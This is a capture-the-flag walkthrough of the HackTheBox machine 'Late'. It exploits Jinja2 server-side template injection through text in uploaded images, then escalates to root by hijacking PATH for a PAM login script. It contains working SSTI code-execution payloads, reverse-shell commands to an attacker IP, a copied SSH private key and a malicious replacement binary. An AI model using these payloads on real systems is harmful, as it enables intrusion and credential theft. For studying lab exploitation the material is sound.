# Late - Easy

```sh
sudo vim /etc/hosts
# add late.htb

nmap -T4 -p- -A -Pn -v late.htb
# TCP scan

sudo nmap -sU -Pn -v late.htb
# UDP scan
```

* open ports & services:

    * 22/tcp - ssh - OpenSSH 7.6p1 Ubuntu 4ubuntu0.6
    * 80/tcp - http - nginx 1.14.0

* the webpage is for online image tools and utilities

* the webpage links to a subdomain at 'images.late.htb' - update this entry in ```/etc/hosts```

* the footer also provides an email address - 'support@late.htb'

* there is another page at '/contact.html' - this includes a contact form; but there's no data or POST requests sent when submitted

* the subdomain 'images.late.htb' shows an input form for uploading image files - it's given that this Flask app converts image files to text documents

* we can upload a sample image and try to check the nature of the request using Burp Suite:

    * on submitting the image, the webapp does a POST call to the '/scanner' endpoint, with the image file data

    * in response, we get a file download option for 'results.txt' - the response headers include ```Content-Disposition: attachment; filename=results.txt```, and the response data includes the text file content

    * the 'results.txt' file contains the words seen in the image - so this does a visual scan of the words from the image, and copies it to a text file

    * the text result is enclosed in ```<p> & </p>``` tags

* we can test for a few injection attacks as that seems to be the probable vector here

* we can start testing for two types of injection attacks first:

    * HTML/command injection - as the webapp uses ```<p>``` tag to wrap text content, we can try injecting ```</p>``` in the image text

    * SSTI (server-side template injection) - as it's a Flask webapp, SSTI is one of the first attacks we should test for

* to generate images with custom payloads, we can use Paint or alternative apps on Linux - such as LibreOffice Draw

* we can generate JPEG images with sample payloads to test first:

    * ```</p> Test```
    * ```{7*7}```
    * ```{{7*7}}```

* we can test with simple payloads first to see if the webapp responds any differently

* with the ```</p>``` injection payloads, the 'results.txt' file does not show anything interesting as it just adds an extra ```</p>``` tag at the end of the file

* with the SSTI payloads, if we generate an image with the SSTI payloads and get it scanned, the 'results.txt' file interprets ```{{7*7}}``` as ```49```

* this means the webapp is vulnerable to SSTI, and could be using a template such as Jinja2 or Twig

* next, we can test for [SSTI to RCE](https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html), using common payloads - we can test by setting up a ```tcpdump``` listener for any pings:

    ```sh
    sudo tcpdump -i tun0 icmp and src host images.late.htb
    # listen for ping packets only from specific host
    ```

* next, generate images using LibreOffice Draw - we can create different images for each RCE payload to test accurately - we need to check for Python templates as it is a Flask webapp:

    * ```{{os.system('ping -c 3 10.10.14.49')}}```
    * ```{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('ping -c 3 10.10.14.49').read()}}```
    * ```{{self._TemplateReference__context.joiner.__init__.__globals__.os.popen('ping -c 3 10.10.14.49').read()}}```
    * ```{{self._TemplateReference__context.namespace.__init__.__globals__.os.popen('ping -c 3 10.10.14.49').read()}}```

* if we try to use any of the payloads, we get an error - "Error occured while processing the image" - and it points to the usage of single apostrophe ```'```

* if we use double-quotes, backticks or slashes in our payload to replace single-quotes, we get the same error

* if we use a modified payload such as - ```{{self._TemplateReference__context.joiner.__init__.__globals__.os.popen( ' whoami ' ).read()}}``` - we get the error "expected token 'end of print statement', got 'globals__'"

* Googling for this error confirms it is specific to Jinja2 template

* we can test [SSTI payloads specific to Jinja2](https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/jinja2-ssti.html) - this includes other RCE payloads to bypass filters:

    * ```{{ ' '.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read() }}```
    * ```{% if 7*7 == 49 %}OK{% endif %}``` - this works, and the 'results.txt' file contains 'OK'
    * ```{% with a = config.__class__.from_envvar.__globals__.__builtins__.__import__("os").popen("id").read() %}{{ a }}{% endwith %}```
    * ```{% if 'os' in lipsum.__globals__ %}OS_OK{% endif %}```
    * ```{% if cycler.__init__.__globals__ %}G_OK{% endif %}``` - this works, and the 'results.txt' file contains 'G_OK'
    * ```{% print(cycler.__init__.__globals__['os'].popen('id').read()) %}``` - this works, and we get the ```id``` output showing user 'svc_acc'

* the SSTI payload ```{% print(cycler.__init__.__globals__['os'].popen('id').read()) %}``` works, and we have RCE now

* we can test with the ping command as well - ```{% print(cycler.__init__.__globals__['os'].popen('ping -c 3 10.10.14.49').read()) %}``` (as long as we can fit it in one single line in the image) - and we get the ICMP packets on ```tcpdump```, as well as the ```ping``` output in the 'results.txt' file

* we can use this to get reverse shell now - setup a listener using ```nc -nvlp 4444```

* then, we can use the following payload for the image and upload it - ```{% print(cycler.__init__.__globals__['os'].popen('busybox nc 10.10.14.49 4444 -e sh').read()) %}``` - this works, and we get reverse shell (ensure the font is readable - like 'Nimbus Sans' - large enough to be visible, and in a single line - dimensions of image can be modified)

* in reverse shell:

    ```sh
    id
    # svc_acc

    # stabilise shell
    python3 -c 'import pty;pty.spawn("/bin/bash")'
    export TERM=xterm
    # Ctrl+Z
    stty raw -echo; fg
    # Enter twice

    pwd
    # '/home/svc_acc/app'

    ls -la
    # check the webapp files

    cat main.py

    cat wsgi.py
    ```

* the 'main.py' file discloses a secret key '_5#y2L"F4Q8z\n\xec]/'; the script also shows that it uses the Python library ```pytesseract``` to extract the text from images

* the 'wsgi.py' script shows the webapp is running on port 50816 and exposed globally

* we can check other files for any other info:

    ```sh
    cd
    # navigate to home dir

    ls -la

    cat user.txt
    # user flag

    ls -la .ssh/
    # we have the SSH private keys as well

    sudo -l
    # we can try the secret key as password here
    # but that does not work

    ls -la /home
    # only one user - 'svc_acc'

    ls -la /
    ```

* we can try using the SSH keys and login via SSH:

    ```sh
    ls -la .ssh/

    cat .ssh/id_rsa
    # copy this private key file contents
    ```

    ```sh
    # on attacker

    vim svc_acc_id
    # paste private key

    chmod 600 svc_acc_id

    ssh -i svc_acc_id svc_acc@late.htb
    # this works
    ```

* we can try using ```linpeas``` for initial enum - fetch script from attacker:

    ```sh
    wget http://10.10.14.49:8000/linpeas.sh

    chmod +x linpeas.sh && ./linpeas.sh
    ```

* findings from ```linpeas```:

    * target is running Linux version 4.15.0-175-generic, Ubuntu 18.04.5
    * sudo version 1.8.21p2
    * PATH variable includes ```/usr/local/sbin``` highlighted as writable
    * running processes includes ```sendmail```
    * non-default cronjobs at ```/etc/cron.d/sendmail``` and ```/etc/cron.daily/sendmail``` found
    * writable directory ```/usr/local/sbin``` included in the PATH variables for ```crontab```
    * local-only listeners running on ports 25, 8000 and 587; 8000 seems to be used for the webapp found earlier
    * non-default writable script found at ```/usr/local/sbin/ssh-alert.sh```
    * unknown SUID binary ```/usr/sbin/sensible-mda``` highlighted
    * unknown SGID binary ```/usr/lib/sm.bin/mailstats``` highlighted
    * ```/var/mail/root``` highlighted as a file modified in last 5 mins
    * mail-related backups found - ```/var/backups/sendmail.cf.bak```, ```/var/backups/submit.cf.bak```, ```/var/backups/submit.mc.bak```, ```/var/backups/sendmail.mc.bak```

* first, we can check the custom writable script ```/usr/local/sbin/ssh-alert.sh```:

    ```sh
    #!/bin/bash

    RECIPIENT="root@late.htb"
    SUBJECT="Email from Server Login: SSH Alert"

    BODY="
    A SSH login was detected.

            User:        $PAM_USER
            User IP Host: $PAM_RHOST
            Service:     $PAM_SERVICE
            TTY:         $PAM_TTY
            Date:        `date`
            Server:      `uname -a`
    "

    if [ ${PAM_TYPE} = "open_session" ]; then
            echo "Subject:${SUBJECT} ${BODY}" | /usr/sbin/sendmail ${RECIPIENT}
    fi
    ```

    * the script uses ```sendmail``` to send an email to 'root@late.htb' every time an SSH login is detected

    * the SSH session creation is detected using the ```PAM_TYPE``` variable

    * the script also refers the binaries ```date``` and ```uname``` - but it does not use absolute paths

    * the script does not do any actual monitoring; so it could be configured as a cronjob or as a PAM session hook

    * in this case, we can confirm it is configured as a PAM session hook by checking the files under ```/etc/pam.d```

    * the file ```/etc/pam.d/sshd``` includes the custom script tagged at the end - ```session required pam_exec.so /usr/local/sbin/ssh-alert.sh```

    * the 'required' keyword used for this means that the SSH authentication must work for the script to be executed correctly

* checking the script shows that it refers the ```date``` and ```uname``` binaries without using their absolute paths

* as we have write access to the script, as well as to the directory ```/usr/local/sbin``` which is included in PATH variable, we can try to exploit this using the path hijacking method:

    ```sh
    echo $PATH
    # '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin'

    which date
    # '/bin/date'

    # we can create a malicious 'date' binary
    # in the writable dir which is part of PATH

    echo 'busybox nc 10.10.14.49 6666 -e sh' > /usr/local/sbin/date

    chmod +x /usr/local/sbin/date

    which date
    # '/usr/local/sbin/date'
    # reads from the new dir, since it is part of PATH first
    ```

    ```sh
    # on attacker

    # setup listener
    nc -nvlp 6666

    # SSH to target as 'svc_acc' to trigger the script
    ssh -i svc_acc_id svc_acc@late.htb
    
    # this works and we get root shell on listener
    ```

    ```sh
    # on listener
    id
    # root

    cat /root/root.txt
    # root flag
    ```
